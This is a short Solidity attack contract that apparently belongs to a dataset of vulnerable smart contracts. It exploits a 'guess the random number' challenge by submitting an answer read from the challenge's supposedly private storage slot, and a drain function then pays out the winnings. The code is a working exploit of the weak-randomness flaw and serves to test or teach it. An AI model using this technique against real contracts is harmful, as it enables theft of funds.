pragma solidity ^0.4.24;

import "../dataset/bad_randomness/guess_the_random_number.sol";

contract GuessTheRandomNumberAttack {
    GuessTheRandomNumberChallenge public challenge;

    function GuessTheRandomNumberAttack(address _challenge) public {
        challenge = GuessTheRandomNumberChallenge(_challenge);
    }

    // The randomness is derived from on-chain data (blockhash, now) and stored
    // in a private variable, but private only hides it at the Solidity level:
    // the value still lives in storage slot 0 and can be read by anyone.
    // The test reads it and passes it in here.
    function attack(uint8 answer) public payable {
        require(msg.value == 1 ether);
        challenge.guess.value(1 ether)(answer);
    }

    function drain() public {
        msg.sender.transfer(address(this).balance);
    }

    function() public payable {}
}
